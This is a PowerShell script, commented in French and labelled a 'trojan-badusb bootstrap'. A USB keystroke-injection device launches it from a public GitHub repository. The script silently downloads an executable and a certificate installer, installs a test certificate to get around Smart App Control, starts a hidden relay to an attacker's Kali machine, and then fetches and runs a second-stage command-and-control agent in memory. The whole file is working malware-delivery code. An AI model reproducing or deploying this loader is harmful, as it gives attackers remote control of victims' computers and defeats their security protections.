# ============================================================
#  t.ps1 - trojan-badusb bootstrap via c2link + GitHub
#  Repo: Azefayer/payloads_pass (branch main, public)
#  Ducky: iex (irm 'https://github.com/Azefayer/payloads_pass/raw/main/t.ps1')
#
#  Pour une cible SANS Tailscale :
#    1. telecharge c2link.exe + c2link.json + cert-install.cmd depuis GitHub
#    2. installe le certificat (Smart App Control), lance c2link
#    3. attend le relais 127.0.0.1:8000 (vers Kali:8000 via tailnet)
#    4. telecharge stage1.ps1 depuis le relais et l'execute avec -C2Link
#  L'agent garde $C2 = http://127.0.0.1:8000 (c2link fait le pont).
# ============================================================
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
try { [Net.ServicePointManager]::SecurityProtocol = 3072 } catch {}   # TLS 1.2

$Raw  = 'https://raw.githubusercontent.com/Azefayer/payloads_pass/main'
$Work = Join-Path $env:TEMP 'bpcache'
$Log  = Join-Path $Work 'trojan.log'
New-Item -ItemType Directory -Force -Path $Work | Out-Null

function Trace([string]$msg) {
    try { Add-Content -LiteralPath $Log -Value ("[" + (Get-Date -Format 'HH:mm:ss') + "] " + $msg) } catch {}
}

function New-Wc {
    $wc = New-Object Net.WebClient
    try {
        $wc.Proxy = [Net.WebRequest]::GetSystemWebProxy()
        $wc.Proxy.Credentials = [Net.CredentialCache]::DefaultCredentials
    } catch {}
    return $wc
}

$exe  = Join-Path $Work 'c2link.exe'
$cfg  = Join-Path $Work 'c2link.json'
$cert = Join-Path $Work 'cert-install.cmd'

Trace "start"
try {
    $wc = New-Wc
    $wc.DownloadFile("$Raw/c2link.exe", $exe)
    $wc.DownloadFile("$Raw/c2link.json", $cfg)
    $wc.DownloadFile("$Raw/cert-install.cmd", $cert)
    Unblock-File -LiteralPath $exe -ErrorAction SilentlyContinue
} catch { Trace "download: $($_.Exception.Message)" }

# Certificat "Hinoki Test" : sans lui, Smart App Control peut bloquer c2link.
if (Test-Path -LiteralPath $cert) {
    & cmd.exe /c $cert 2>$null | Out-Null
}

# c2link : une seule instance (si le port est deja pris, le second sort).
$running = Get-CimInstance Win32_Process -Filter "Name='c2link.exe'"
if (-not $running -and (Test-Path -LiteralPath $exe)) {
    Start-Process -FilePath $exe -WindowStyle Hidden
    Trace "c2link started"
}

# Attendre le relais local (max 20 s).
$up = $false
for ($i = 0; $i -lt 100; $i++) {
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.Connect('127.0.0.1', 8000)
        $tcp.Close()
        $up = $true
        break
    } catch { Start-Sleep -Milliseconds 200 }
}
Trace "relay up: $up"

if ($up) {
    try {
        $sb = [scriptblock]::Create(
            (New-Wc).DownloadString('http://127.0.0.1:8000/payload/stage1.ps1'))
        & $sb -C2 'http://127.0.0.1:8000' -C2Link $exe
        Trace "stage1 done"
    } catch { Trace "stage1: $($_.Exception.Message)" }
}
